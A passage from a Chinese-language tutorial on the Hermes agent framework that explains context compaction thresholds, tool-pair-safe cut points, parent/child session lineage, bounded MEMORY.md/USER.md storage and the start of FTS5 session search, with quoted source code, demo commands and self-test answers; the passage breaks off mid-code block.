3. 目标 3：理解父子会话血缘、摘要回退链、缓存断点与压缩重建之间的配合关系。

前置：第 6 章预检步骤、第 10 章冻结 prompt 与缓存断点；需要读 `mini_hermes/compaction.py` 的 `ContextCompressor`、`mini_hermes/message.py` 的 `tool_pairs` 与 `validate_alternation`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 压力（pressure） | 当前历史估算 token 占上下文窗口的比例 | `compressor.pressure` |
| 预检阈值（preflight threshold） | 每轮开头触发压缩的压力比例，mini/源码默认 0.50 | `preflight_ratio` |
| 卫生阈值（hygiene threshold） | Gateway 轮间自动压缩的比例，mini 默认 0.85 | `hygiene_ratio` |
| 切点（boundary） | 早段被折叠与尾部保留之间的消息下标 | `choose_boundary` |
| 工具对（tool pair） | 一条 assistant(tool_calls) 与其后紧随的 tool 消息闭区间，压缩不能切开 | `tool_pairs` |
| 父子血缘（child session） | 压缩早段归档到子会话，父会话完整可查，靠 lineage 串联 | `create_child_session` |
| 摘要回退（fallback summarizer） | 主摘要器失败时兜底的静态摘要器，策略标记 fallback | `fallback_summarizer` |

### 三、真实源码逐段讲解

两个触发阈值。 真实工程压缩阈值在 `hermes_cli/config_defaults.py:569` 配置为 `threshold: 0.50`：上下文用量超过该比例即触发；窗口小于 512K 的模型还有 0.75 的下限（只升不降）。另有 `threshold_tokens` 绝对 token 上限，取比例与绝对数的较小值。mini 版对应两个比例：`preflight_compact_ratio=0.50`（每轮开头预检）、`hygiene_compact_ratio=0.85`（Gateway 轮间卫生压缩），`keep_last_messages=20` 是尾部至少保留的消息数。

```
# ── hermes-agent/hermes_cli/config_defaults.py（第 566–575 行，文件共 3032 行）
        # threshold: compress when context usage exceeds this ratio. Models with windows below 512K
        # are floored at 0.75 (raise-only) so compaction doesn't fire with half the window free; set
        # above 0.75 to override the floor.
        "threshold": 0.50,
        # threshold_tokens: optional absolute token cap — when set, compression triggers at the
        # lower of the ratio threshold and this count. Clamped to the model's context length.
        # Off by default: no single count suits windows from 64K to 1M+, so the ratio decides.
        "threshold_tokens": None,
        # "progress_notices": False,    # opt-in (#52995): when True, routine compression
        "target_ratio": 0.20,         # fraction of threshold to preserve as recent tail
```

真实压缩器的尾部保护与工具对清理。 `agent/context_compressor.py`（4931 行）的压缩器初始化参数里 `protect_first_n=3`、`protect_last_n=20`：头部 3 条与尾部 20 条消息在裁剪时受保护；`tail_mode` 分 `lean`（小尾 + 摘要要点）与 `legacy`（0.20×窗口原文尾）。压缩后 `_sanitize_tool_pairs` 清理孤立工具结果与孤立工具调用：无对应结果的 tool 消息删掉，未应答的 tool_call 剥掉；在途保护——压缩可能在执行器回填结果前触发，最后一条非 tool 的 assistant 调用视为待处理，整体保留原文。

```
# ── hermes-agent/agent/context_compressor.py（第 2537–2562 行，文件共 4931 行）
        self, model: str, threshold_percent: float = 0.50, protect_first_n: int = 3, protect_last_n: int = 20,
        summary_target_ratio: float = 0.20, quiet_mode: bool = False, summary_model_override: str | None = None,
        base_url: str = "", api_key: str = "", config_context_length: int | None = None, provider: str = "",
        api_mode: str = "", abort_on_summary_failure: bool = False, max_tokens: int | None = None,
        model_thresholds: dict[str, float] | None = None, threshold_tokens_cap: Any = None,
        proactive_prune_tokens: int = 0, proactive_prune_min_result_chars: int = 8000,
        proactive_prune_min_reclaim_tokens: int = 4096, min_tail_user_messages: int = 1, tail_mode: str = "lean",
        custom_providers: list | None = None,
    ):
        self.model, self.base_url, self.api_key, self.provider, self.api_mode = model, base_url, api_key, provider, api_mode
        # "lean" = small clamped tail + verbatim-user summary section; "legacy" = 0.20*window tail.
        self.tail_mode = tail_mode if tail_mode in ("legacy", "lean") else "lean"
        # Per-model context_length overrides live in custom_providers; without them deferred
        # resolution falls back to the hardcoded family catalog (#83324).
        self.custom_providers = custom_providers or None
        # Per-model overrides (longest substring match wins); floor applied on top.
        self.model_thresholds = model_thresholds or {}
        # Raw config value, before override/floor; fallback when switching to a model with no override.
        self._config_threshold_percent = threshold_percent
        self._base_threshold_percent = resolve_model_threshold(model, self.model_thresholds, threshold_percent, provider)
        self.threshold_percent = self._base_threshold_percent
        # Effective trigger = min(ratio threshold, cap); re-applied in update_model().
        self.threshold_tokens_cap = self._coerce_threshold_tokens_cap(threshold_tokens_cap)
        # Aux summariser window installed by the feasibility probe; None until it runs.
        self._aux_context_ceiling: int | None = None
        self.protect_first_n, self.protect_last_n = protect_first_n, protect_last_n
```

mini 切点规则。 `choose_boundary` 先按“保留最后 `keep_last` 条”在 body 里算切点，再换算回含 system 的下标；若切点落在某个工具对闭区间内，把切点前移到该对起点，整对划入保留侧；若切点落在 tool 消息上，继续前移到该对起点。这保证压缩后历史里不会出现“有工具调用没结果”或“有结果没调用”的半截对。

```
# ── mini_hermes/compaction.py（第 82–97 行，文件共 160 行）
    def choose_boundary(self, messages: list[dict[str, Any]]) -> int:
        body = [m for m in messages if m["role"] != "system"]
        if len(body) <= self.keep_last:
            return len(messages)
        cut_in_body = len(body) - self.keep_last
        # 把 body 下标换算成 messages 下标（system 只可能在最前）
        offset = len(messages) - len(body)
        cut = cut_in_body + offset
        for start, end in M.tool_pairs(messages):
            if start < cut <= end:
                cut = start  # 整对划入“保留”一侧
                break
        # 若切点落在 tool 消息上（说明前一对跨界），继续前移到该对起点
        while cut > 0 and cut < len(messages) and messages[cut]["role"] == "tool":
            cut -= 1
        return cut
```

压缩流程与摘要回退。 `compress` 先判断是否达阈值（hygiene 走 85%，其余走预检）；未达阈值返回 `skipped`。触发后先调 `on_pre_compress` 刷记忆盘（真实工程对应压缩前 checkpoint，记忆先落库再折叠）；算切点、折叠早段；主摘要器产出摘要，抛错或返回空摘要时落到 `fallback_summarizer`，再不行用内置静态摘要器，`strategy` 标记 `llm`/`fallback`。摘要文本与保留下来的首条 user 合并，避免出现连续两条 user（规则 R5）；没有首条 user 时新开一条 user 承载摘要。

```
# ── mini_hermes/compaction.py（第 100–159 行，文件共 160 行）
    def compress(
        self,
        messages: list[dict[str, Any]],
        *,
        reason: str = "preflight",
        session_id: str | None = None,
        session_store: Any = None,
        on_pre_compress: Callable[[list[dict[str, Any]]], None] | None = None,
    ) -> CompactionResult:
        fired = self.should_compress_hygiene(messages) if reason == "hygiene" else self.should_compress_preflight(messages)
        if not fired:
            return CompactionResult(happened=False, reason="skipped", messages=list(messages), strategy="none")

        flushed = False
        if on_pre_compress is not None:      # 压缩前先把记忆刷盘（真实工程 on_pre_compress checkpoint）
            on_pre_compress(messages)
            flushed = True

        cut = self.choose_boundary(messages)
        if cut >= len(messages) or cut <= 0:
            return CompactionResult(happened=False, reason="skipped", messages=list(messages), strategy="none", memory_flushed=flushed)

        dropped = [m for m in messages[:cut] if m["role"] != "system"]
        tail = list(messages[cut:])
        system_msgs = [m for m in messages[:cut] if m["role"] == "system"]

        strategy = "llm"
        try:
            summary = self.summarizer(dropped)
            if not summary.strip():
                raise ValueError("空摘要")
        except Exception:
            if self.fallback_summarizer is not None:
                summary = self.fallback_summarizer(dropped)
                strategy = "fallback"
            else:
                summary = default_summarizer(dropped)
                strategy = "fallback"

        summary_text = f"[上下文摘要 · 早前 {len(dropped)} 条消息已折叠]\n{summary}"
        # 摘要与保留下来的第一条 user 合并，避免出现连续两条 user（严格交替规则 R5）
        if tail and tail[0]["role"] == "user":
            first = dict(tail[0])
            first["content"] = summary_text + "\n\n" + M.content_text(tail[0])
            tail = [first] + tail[1:]
        else:
            tail = [M.user(summary_text)] + tail

        new_messages = system_msgs + tail
        child_id = None
        if session_store is not None and session_id:
            child_id = session_store.create_child_session(session_id, summary_text)

        result = CompactionResult(
            happened=True, reason=reason, messages=new_messages, summary=summary_text,
            dropped=len(dropped), kept=len(tail), strategy=strategy,
            child_session_id=child_id, parent_session_id=session_id, boundary=cut, memory_flushed=flushed,
        )
        self.history.append({"reason": reason, "dropped": len(dropped), "kept": len(tail), "strategy": strategy,
                             "pressure_before": round(self.pressure(messages), 3)})
```

父子会话血缘。 压缩不是把早段消息丢掉：`session_store.create_child_session(parent_id, summary)` 为折叠内容建子会话，父会话消息完整保留，`lineage` 沿 `parent_session_id` 串出链、根与深度。demo 第 2 段 10 轮历史（23 条）压缩后保留 3 条 + 摘要，子会话挂在父会话下；第 3 段断言 `chain`、`root`、`depth`，父会话消息数仍为 23。

摘要失败的兜底。 真实工程摘要由辅助模型生成，失败有冷却与静态摘要兜底（`_build_static_fallback_summary` / `_fallback_summary_for_window`）；摘要器不可用时不阻断本轮——历史保持无损返回，下一轮再试。mini 版 `fallback_summarizer` 注入即可在主摘要器抛错时接管，`strategy` 记 `fallback`。

压缩与缓存断点配合。 压缩重建 prompt 时 stable/context 字节不变（第 10 章 `rebuild_after_compaction`），volatile 重取快照；`CachePlan` 断点仍只打在稳定前缀与最后消息上。demo 第 5 段断言 stable 块、context 块带 `cache_control`，volatile 块不带；最后一条消息带移动断点；第 6 段在 volatile 追加新细节后 stable 字节仍一致。

压力估算口径。 `pressure` 用历史估算 token 除以上下文窗口：mini 版按 2.75 字符/token 粗估，再为每条消息加固定余量；真实工程有更细的消息 token 估算（含工具调用参数、 reasoning 与图片占用），并结合模型实际窗口判断。粗估偏保守的好处是提前留出余量，避免压到窗口边缘才紧急折叠；代价是压力比例只用于触发判断，不等于上游精确计费。阈值比较分两路：预检在每轮请求前跑，卫生压缩在轮间空闲跑，Gateway 长驻进程还会在消息间隙做被动维护，避免在用户等待的请求路径上做重摘要。

切点的尾部保护与在途保护。 除了保留最后 `keep_last` 条，真实压缩器还保护头部前几条消息（`protect_first_n=3`），让会话开场的任务目标与约束始终可见；尾部工具密集的轮次受 `protect_last_n=20` 保护，超出部分才按 token 预算裁剪。在途保护针对“压缩触发时工具结果尚未回填”的窗口：最后一条非 tool 的 assistant 调用视为待处理，整体保留原文，等下一轮结果落地后再纳入折叠；`_sanitize_tool_pairs` 再清理可能残留的孤儿结果与未应答调用。mini 版 `choose_boundary` 只实现尾部保留与工具对不拆，头部保护与在途保护以注释形式标注为简化。

摘要内容约束与回退分层。 摘要提示词要求保留用户目标、已确认事实、关键数字与出处、未完成事项、动过的文件或工具结果，不编造未出现的信息；主摘要器（辅助模型）失败或返回空摘要时，先落到注入的 `fallback_summarizer`，再不行用内置静态摘要器——按角色把早段消息压成要点行，`strategy` 标记 `llm`/`fallback`。真实工程摘要失败有冷却期：短时间内反复失败不再频繁调用辅助模型，历史保持无损，等下一轮再试；摘要质量受辅助模型能力约束，这也是压缩效果与所选辅助模型强相关的原因。

为什么这样设计 / 代价是什么。 有损摘要用早段上下文换窗口可控：长会话不会无限撑爆上下文，代价是信息损失——被折叠的细节、数字、出处在摘要里可能变形，关键事实必须靠摘要要点清单与 session_search 兜底回查。工具对不拆是为了守住消息协议合法性，但也意味着尾部工具密集的轮次会挤占可折叠空间；父子会话血缘把归档成本转嫁到存储，换取历史可追溯。双阈值（50% 预检、85% 卫生）是在“早折叠省 token”与“少折叠保上下文”之间折中：预检偏早，给请求留出余量；卫生偏晚，减少不必要的摘要损耗。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_11_compress_cache
```

或直接：

```
python demos\demo_11_compress_cache.py
```

快照 `outputs/expected/demo_11_compress_cache.txt` 关键输出：

```
- light 压力: 0.463
- 预检是否触发: False
- dropped / kept: 20 / 3
- boundary: 21
- 摘要首行: [上下文摘要 · 早前 20 条消息已折叠]
- fallback.strategy: fallback
```

轻量历史压力 0.463 未达 0.50，`happened: False`、`reason: skipped`；重型历史触发预检，折叠 20 条保留 3 条，压缩后首条角色为 system、无连续 user；主摘要器抛错时回退摘要策略标记 `fallback`。

### 五、自测题与答案

1. 预检压缩与卫生压缩的阈值各是多少？分别在什么时机触发？

答案：预检 50%（`preflight_ratio`），每轮开头判断，达阈值先折叠再发请求；卫生 85%（`hygiene_ratio`），Gateway 轮间自动维护。真实工程默认 `threshold 0.50`，小窗口模型有 0.75 下限（`config_defaults.py:569`）。

2. 为什么压缩切点不能切开工具调用与结果对？切点落在工具对上时怎么处理？

答案：切开后会留下孤立 tool_call 或孤立 tool 消息，违反交替协议并导致后续请求校验失败。`choose_boundary` 检测切点落在某对闭区间内时前移到该对起点，整对划入保留侧；真实工程压缩后再由 `_sanitize_tool_pairs` 兜底清理残余孤儿。

3. 压缩产生的子会话和父会话是什么关系？为什么不直接删掉早段消息？

答案：子会话归档折叠内容并挂摘要，父会话完整保留，`lineage` 沿 parent 链追溯根与深度。不删历史是为了可追溯与回查：关键事实可经 session_search 回到原始轮次，摘要只承担短上下文内的要点传递。

4. 面试追问：有损摘要必然丢信息，生产级 Harness 怎么控制损失？

答案：切点保护头尾、工具对不拆；摘要要点清单强制保留用户目标、已确认事实、关键数字与出处、未完成事项；关键事实走 session_search 回查原始会话；摘要失败不阻断本轮、历史保持无损；压缩重建时 stable 前缀不动以保住缓存。代价是摘要质量依赖辅助模型，且早段细节在摘要外仍可能丢失，需要在产品层明确“可回查”的兜底通道。

# 第三篇 学习闭环：运行时自己写、自己改、自己清理

> 本篇是整本教程的"戏眼"。前两篇讲的是一个 agent 怎样在一轮之内读懂请求、调用工具、把回答说出来；本篇回答的是另一件事：这个 agent 怎样在跨会话的时间尺度上积累经验、沉淀规则、修剪陈旧内容，并把会话变成可复用的训练数据。Hermes 的定位是"the only agent with a built-in learning loop"，这条闭环由六块机制拼成：有界记忆（第 12 章）、跨会话检索（第 13 章）、技能自写（第 14 章）、技能自进化与 Curator（第 15 章）、外部记忆提供者与用户建模（第 16 章）、轨迹与训练数据导出（第 17 章）。六块机制每一块都带边界、带锁、带失败路径，这也是第 29 章回头逐条复盘代价时的素材库。

## 第 12 章 有界记忆：MEMORY.md 与 USER.md

这一章讲 Hermes 最基础的"长期记忆"机制：两份 Markdown 文件、两个字符上限、一组受限的写动作，以及"超限拒绝而不是静默丢数据"的提交校验。对应案例 `demos/demo_12_bounded_memory.py`，快照 `outputs/expected/demo_12_bounded_memory.txt`，教学内核 `mini_hermes/memory.py`、`mini_hermes/config.py`。

### 一、本章目标与前置

1. 说清两份记忆文件的落盘位置、字符上限与 token 估算口径：`MEMORY.md` 2200 字符（约 800 token）、`USER.md` 1375 字符（约 500 token），两者各占各的配额，互不挤占。

2. 掌握 `memory` 工具的写动作语义：`add / replace / patch / remove`，`old_text` 走子串（含引号折叠）唯一匹配；理解为什么这个工具没有 read 动作。

3. 理解"有界"二字的工程含义：写入前在候选结果上做上限校验，超限返回失败并完整保留原文，而不是截断、覆盖或悄悄丢弃；同时认识有界记忆写满后必然丢信息的代价（衔接第 29 章）。

前置：第 6 章 AIAgent 单轮生命周期（轮末写 session 与刷记忆）；第 10 章 Prompt 三层组装（记忆落在 volatile 层、会话开始时冻结成快照）；需要先读 `mini_hermes/memory.py` 的 `MemoryStore` 与 `memory_tool`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| MEMORY.md | agent 自身的长期事实记忆（环境事实、稳定偏好、流程口径），存于 `~/.hermes/memories/` | 两份文件之一，2200 字符上限 |
| USER.md | 用户画像（角色、职责、表达偏好），与 MEMORY.md 独立配额 | 两份文件之一，1375 字符上限 |
| 条目（entry） | 一份记忆文件内被 `§` 分隔符切开的一条事实记录 | `MemoryStore.entries` 的列表元素 |
| volatile 层快照 | 会话开始时读入系统 prompt 的记忆文本副本；会话中改写文件不改变本轮 prompt | `_system_prompt_snapshot`，第 10 章已讲 |
| 超限拒绝（over_limit） | 候选结果超限时整批不生效、原文保留并返回失败类别的错误 | `_commit` 校验、`_add_overflow` |
| old_text 子串匹配 | 替换/删除时凭条目内一段文字定位，命中多条或零条都拒绝 | `_locate` 与真实源码 `_pin_matched_entries` |

### 三、真实源码逐段讲解

结论先行：Hermes 的长期记忆不是数据库，而是两份人可读、agent 可写的 Markdown 文件；模型在每轮开始时通过系统 prompt 看到这两份文件的冻结快照，因此工具侧不需要提供"读记忆"动作——能看到的内容本来就在上下文里。所有写操作都先在内存里拼出候选条目列表，校验字符上限后才落盘；任何一步失败，磁盘上的原文保持不变。

锁定源码里，`MemoryStore` 是每个 AIAgent 实例一份的有界记忆存储，构造参数就是两个字符上限，并且同时持有一份加载时冻结的 prompt 快照：

```
# ── hermes-agent/tools/memory_tool_store.py（第 269–287 行，文件共 905 行）
class MemoryStore:
    """Bounded curated memory with file persistence; one instance per AIAgent.
    ``_system_prompt_snapshot`` is frozen at load time (prefix-cache stable);
    ``memory_entries`` / ``user_entries`` are live state persisted to disk."""

    # Failed consolidation attempts (overflow / zero-match) allowed per turn before
    # a TERMINAL "save skipped" result, so a fragile replace/add can't loop the turn
    # to budget exhaustion and suppress the user's reply.
    # See #42405.
    _MAX_CONSOLIDATION_FAILURES_PER_TURN = 3

    def __init__(self, memory_char_limit: int = 2200, user_char_limit: int = 1375, *,
                 memory_enabled: bool = True, user_profile_enabled: bool = True):
        self.memory_entries: list[str] = []
        self.user_entries: list[str] = []
        self.memory_char_limit, self.user_char_limit = memory_char_limit, user_char_limit
        self.memory_enabled, self.user_profile_enabled = memory_enabled, user_profile_enabled
        self._system_prompt_snapshot: dict[str, str] = {"memory": "", "user": ""}
        self._consolidation_failures = 0  # per turn; reset by reset_consolidation_failures()
```

逐段看：`memory_entries / user_entries` 是两份活的列表，是本轮所有改写的目标；`memory_char_limit / user_char_limit` 是各自的硬上限；`_system_prompt_snapshot` 在 `load_from_disk` 时被冻结，专门喂给系统 prompt——这与第 10 章讲的"stable/context/volatile 三层中记忆走 volatile、会话中不刷新"是同一个设计。`_consolidation_failures` 是每轮计数：一轮之内允许有限次"写不进去再试"的整理尝试，超过次数就返回终态失败，避免模型在记忆工具上空转把迭代预算耗光（源码注释对应 issue #42405）。

动作口径：文档常把记忆工具描述为 add / replace / remove 三动作；锁定源码口径下，`tools/memory_tool.py` 的 `_STORE_ACTIONS` 还包含 `patch`（条目内子串替换）以及批量 `operations`（一批操作作为一个全有或全无的单元提交）。讲义按源码口径写，mini 版实现了 add / replace / patch / remove 四个单条动作：

```
# ── hermes-agent/tools/memory_tool.py（第 108–119 行，文件共 483 行）
_STORE_ACTIONS = {
    "add": (lambda store, target, content, old_text, entry=None: store.add(target, content),
            lambda label, content, old_text: (f"add to {label}", content or "")),
    "replace": (lambda store, target, content, old_text, entry=None: store.replace(target, old_text, content, entry),
                lambda label, content, old_text: (f"replace in {label}",
                                                  f"entry matching: {old_text}\nwhole entry becomes: {content}")),
    "remove": (lambda store, target, content, old_text, entry=None: store.remove(target, old_text, entry),
               lambda label, content, old_text: (f"remove from {label}", old_text or "")),
    "patch": (lambda store, target, content, old_text, entry=None: store.patch(target, old_text, content, entry),
              lambda label, content, old_text: (f"patch in {label}",
                                                f"entry matching: {old_text}\nspan '{old_text}' becomes: {content} "
                                                "(rest of the entry is kept)"))}
```

逐段看：`add` 直接追加内容；`replace` 按 `old_text` 命中整条条目后整条换成 `content`；`remove` 删除命中条目；`patch` 只替换条目内的一段文字，条目其余部分保留。每条 lambda 的第二个返回值是写给审批网关（write-approval gate）的摘要文本：`replace` 必须说清"整条变成什么"，`patch` 必须说清"哪一段变成什么、其余保留"——这是因为记忆写入是要被人审阅的副作用，摘要必须让审阅者不打开原文就能判断改动范围。

mini 教学内核把"先校验、再提交"收敛成 `_commit` 一个关口：四个动作各自先在候选列表上改，最后统一交给 `_commit` 算字符数；超限就返回 `over_limit` 失败，候选列表不回写、磁盘不落盘：

```
# ── mini_hermes/memory.py（第 89–114 行，文件共 285 行）
    def _commit(self, target: str, entries: list[str], action: str) -> dict[str, Any] | None:
        candidate = ENTRY_DELIMITER.join(entries)
        if len(candidate) > self.limits[target]:
            return self._fail(
                target,
                f"超限：写入后 {len(candidate)} 字符 > 上限 {self.limits[target]}；请先 remove/patch 或改写得更短（本次写入未生效，原内容完整保留）",
                "over_limit",
            )
        self.entries[target] = entries
        self.save()
        return None

    def add(self, target: str, content: str) -> dict[str, Any]:
        content = (content or "").strip()
        if not content:
            return self._fail(target, "content 不能为空")
        if "§" in content:
            return self._fail(target, "条目内不允许出现 § 分隔符")
        if any(_norm(content) == _norm(e) for e in self.entries[target]):
            return self._fail(target, "重复条目")
        new_entries = self.entries[target] + [content]
        err = self._commit(target, new_entries, "add")
        if err:
            return err
        self.writes.append({"action": "add", "target": target, "content": content})
        return self._ok(target, f"已添加条目（{self.usage(target)}）")
```

逐段看：`_commit` 把候选条目用 `§` 重新拼成完整文本，长度超过 `limits[target]` 时直接返回失败字典，失败类别记为 `over_limit`，消息里写清"写入后多少字符、上限多少、本次未生效、原文完整保留"；只有校验通过才替换 `entries` 并 `save()` 落盘。`add` 这一侧额外做了两道前置校验：内容非空、条目内不允许出现 `§` 分隔符（否则下次读盘会把一条错切成两条）、与已有条目去重。`save()` 走临时文件再 `replace`，避免写到一半崩溃留下半截文件。

写动作的重试与终态：真实工程一轮之内允许有限次整理尝试（默认 3 次），超限返回终态失败并提示模型停止重试记忆调用、先回答用户；失败响应里带回当前条目清单与用量，便于模型下一轮做批量整理。批量 `operations` 全有或全无：上限只在批量结果上校验，中间任何一条零命中都整批回滚，不会出现删了旧条目、新条目又没写上的半完成状态。mini 版在 `_commit` 关口体现同一约束：候选列表不过校验就不回写、不落盘。

什么值得记、什么不该记：源码与提示词口径一致，MEMORY.md 只收稳定的环境事实与偏好（"回答先给结论""常用 Python 与线束成本表"），不收一次性任务细节、工具日志、临时中间结论；USER.md 收用户的角色与表达偏好。原因很直接：这两份文件每一轮都要进上下文，写进一条会过期的细节，等于永久占用后续每一轮的配额。第 13 章会给出另一半答案：一次性的历史细节不靠记忆，靠跨会话检索按需找回。

上下文丢失前刷盘：第 11 章讲过压缩前要先把记忆刷盘。真实工程里，压缩动作触发前会调用记忆侧的 checkpoint 钩子（内置存储落盘、外部提供者按其 API 版本持久化），mini 版对应 `MemoryManager.on_pre_compress`：在压缩可能丢弃历史之前，先把当前记忆字符数落盘并写一条刷盘记录。这一步的代价是每轮压缩前多一次磁盘写；换来的是压缩摘要不会丢失刚写进来的事实。

为什么这样设计 / 代价是什么：有界记忆用配额换确定性——上下文预算可控、prompt 可缓存；但代价是写满之后新事实进不来，模型只能靠删除旧条目、patch 缩短或转到技能/外部提供者。源码在 `_oversized_entry_message` 里给出的引导是：可复用的流程不要写进记忆正文，应建成按需加载的技能，记忆里只留一条指针；个人画像事实不进技能。这个"记忆装不下就外移"的分工，正是第 13、14、16 章三条机制存在的理由，也是第 29 章"有界记忆写满会丢信息"这条代价的源头。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_12
```

或单独运行：

```
python demos\demo_12_bounded_memory.py
```

案例为把上限压到 40 字符的教学环境，应看到快照 `outputs/expected/demo_12_bounded_memory.txt` 中的关键输出：

- add 成功后用量回写：`- add #2: {"message": "已添加条目（29/40）", "success": true, "target": "memory", "usage": "29/40"}`；重复条目与 `§` 分隔符都被拒绝。

- 超限 add 被整批拦下：`- 超限 add: {"error": "超限：写入后 51 字符 > 上限 40；请先 remove/patch 或改写得更短（本次写入未生效，原内容完整保留）", "failure_class": "over_limit", ...}`。

- 超限后原文未变：`- 超限后条目未变: ["用户偏好：回答先给结论", "常用 Python；BOM汇总表"]`，用量仍为 `30/40`。

- 落盘快照：`- MEMORY.md 快照: "用户偏好：回答先给结论\n§\n常用 Python；BOM汇总表"`，磁盘文件存在性为 `True`。

### 五、自测题与答案

1. 为什么 `memory` 工具没有提供 read 动作？

答案：记忆文本在会话开始时已作为 volatile 层快照注入系统 prompt，模型在上下文里直接可见；再提供 read 只会多一条冗余工具调用。依据：`MemoryStore._system_prompt_snapshot` 加载时冻结，`memory_tool` 的动作集里没有 read。

2. replace 与 patch 的区别是什么？old_text 命中多条时会怎样？

答案：replace 按 `old_text` 定位整条条目并整条替换；patch 只把条目内一段子串换成新文本、其余保留。定位要求唯一：零命中返回"未匹配到任何条目"，多命中返回"匹配到 N 个条目，请给出更长的唯一子串"，mini 对应 `_locate`，真实工程还有最近邻候选条目提示。

3. 一条新事实很长，一条就超过整个 MEMORY.md 上限，系统会怎么处理？

答案：校验不通过、整条不落盘、原文保留，失败类别 `over_limit`，错误消息建议先整理已有条目、或把流程性内容做成技能再留指针；真实工程 `_add_overflow` 还会要求把"删除/缩短旧条目 + 新增"打包成一个 `operations` 批量提交，只在批量结果上校验上限。

4. （面试追问）记忆为什么必须有字符上限，而不是无限追加？如果无限追加，缓存和成本上会发生什么？

答案：两份记忆每一轮都进入系统 prompt，无限追加会线性推高每轮输入 token，击穿上下文窗口；同时 prompt 前缀变长会破坏 Anthropic 风格的前缀缓存命中，缓存失效后单位成本上升。有界配额把记忆成本变成可预算的固定开销，代价是容量有限、写满需主动整理或外移（详见第 29 章）。

## 第 13 章 跨会话检索 session_search

这一章讲记忆之外的第二条长期记忆通路：把会话历史存进 SQLite，用 FTS5 全文检索按需召回，召回片段带出处、截断后再进上下文。对应案例 `demos/demo_13_session_search.py`，快照 `outputs/expected/demo_13_session_search.txt`，教学内核 `mini_hermes/session.py`。

### 一、本章目标与前置

1. 分清"记忆"与"检索"的分工：稳定事实进 MEMORY.md，历史细节留在会话库里，被问到再搜出来。

2. 理解 FTS5 召回的流程：查询词安全化 → MATCH + bm25 排序 → 片段（snippet）截取 → 带 `[session:seq]` 出处；理解压缩产生的父子子会话怎样沿血缘回溯。

3. 掌握召回结果进上下文前的截断口径（mini `max_chars=1200`），以及为什么不相关查询要有兜底文案。

前置：第 3 章 SQLite 会话持久化与父子血缘；第 11 章压缩产生的子会话；第 12 章有界记忆的容量边界。需要先读 `mini_hermes/session.py` 的 `SessionStore` 与 `SessionSearch`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| FTS5 | SQLite 内置全文检索虚表，按词索引并支持 bm25 相关性排序 | `messages_fts` 虚表 |
| 片段（snippet） | 检索命中处截取的上下文文字，带高亮标记，附出处 | `snippet()` / `_derived_snippet` |
| 血缘（lineage） | 压缩/委派产生的父子会话链，靠 `parent_id` 串联 | `lineage()` 与 `_resolve_to_parent` |
| 压缩摘要 | 压缩轮写入子会话的摘要消息，以固定前缀开头 | `_COMPACTION_PREFIXES` |
| 出处（citation） | 召回结果附带的 `[session_id:seq]`，供回查原会话 | `hit["citation"]` |
| 召回截断 | 摘要文本超长时按字符数截断并加省略号，防止反灌爆上下文 | `SessionSearch.search` 的 `max_chars` |

### 三、真实源码逐段讲解

结论先行：记忆文件装的是"每次都要带在身上的事实"；会话库装的是"用完先存着、需要再翻"的全部历史。`session_search` 是一个 agent 级工具：模型在当前会话里想不起旧细节时主动调用它，工具返回命中片段和出处，而不是把全部历史塞进 prompt。

血缘回溯是检索里容易做错的一环。压缩会把父会话折叠成摘要、产生子会话；委派也可能产生子会话。检索一个会话时，需要沿 `parent_session_id` 走到根，同时区分"压缩分裂"和"委派血缘"两种性质：

```
# ── hermes-agent/tools/session_search_tool.py（第 143–156 行，文件共 1307 行）
def _resolve_to_parent(persistence, session_id: str) -> tuple[str, bool]:
    """Walk parent_session_id to the root -> ``(root_id, has_compression_hop)``; the flag
    separates a compression-split lineage (parent summarised away) from a delegation
    lineage (child still visible to the parent)."""
    visited: set[str] = set()
    cur, has_compression = session_id, False
    while cur and cur not in visited:
        visited.add(cur)
        s = _get_session_meta(persistence, cur)
        has_compression = has_compression or (s is not None and s.end_reason == "compression")
        if s is None or not s.parent_session_id:
            break
        cur = s.parent_session_id
    return cur, has_compression
```

逐段看：`_resolve_to_parent` 沿着父会话链向上走，`visited` 集合防止环引用死循环；`has_compression` 标记沿途是否遇到过 `end_reason == "compression"` 的会话。这个标记区分两种 lineage：压缩分裂的父会话已被摘要折叠，委派子会话仍对父可见。真实工程在浏览/检索时据此决定是否向上隐藏已被摘要替换的内容；mini 版用 `parent_id` 链表模拟同一血缘。

底层检索在持久化层完成。`persistence/sqlite/conversation/search.py` 把查询、过滤、分页交给存储层，返回的是规整后的命中记录元组：

```
# ── hermes-agent/persistence/sqlite/conversation/search.py（第 70–86 行，文件共 98 行）
    def search_messages(
        self, query: str, *, source_filter: Optional[Sequence[str]] = None,
        exclude_sources: Optional[Sequence[str]] = None, role_filter: Optional[Sequence[str]] = None,
        limit: int = 20, offset: int = 0, sort: SearchSort = SearchSort.RELEVANCE, include_inactive: bool = False,
        fields: Optional[Collection[str]] = None, after_ts: Optional[int] = None, before_ts: Optional[int] = None,
        session_ids: Optional[Sequence[str]] = None, compacted_in_session: Optional[str] = None,
        sender_scope: Optional[SenderScope] = None,
    ) -> tuple[SearchHit, ...]:
        holder = self._store.holder()
        with refusals(holder):
            matches = search_messages(holder,
                query, source_filter=_optional_list(source_filter), exclude_sources=_optional_list(exclude_sources),
                role_filter=_optional_list(role_filter), limit=limit, offset=offset, sort=_SORT[sort],
                include_inactive=include_inactive, fields=fields, after_ts=after_ts, before_ts=before_ts,
                session_ids=_optional_list(session_ids), compacted_in_session=compacted_in_session,
                sender_scope=sender_scope)
        return tuple(_hit(match) for match in matches)
```

逐段看：`search_messages` 支持来源/角色过滤、时间边界、会话白名单、相关性排序与分页；`_hit` 再把存储层的 dict 投影成 `SearchHit`（含 session_id、seq、snippet、时间戳、工具名等）。mini 版对应 `SessionStore.search`：FTS5 虚表只索引有文本的 user/assistant/tool 消息，工具调用 JSON 与空内容不参与检索；查询词被逐词加引号、词间 OR，避免 FTS5 语法把用户输入当成查询表达式注入。

召回之后是"进上下文"这一步。mini 的 `SessionSearch` 先调存储层拿命中，再交给摘要函数拼文本，最后按字符数截断：

```
# ── mini_hermes/session.py（第 236–244 行，文件共 247 行）
    def search(self, query: str, *, limit: int = 5, exclude_session: str | None = None) -> dict[str, Any]:
        hits = self.store.search(query, limit=limit, exclude_session=exclude_session)
        summary = self.summarizer(query, hits)
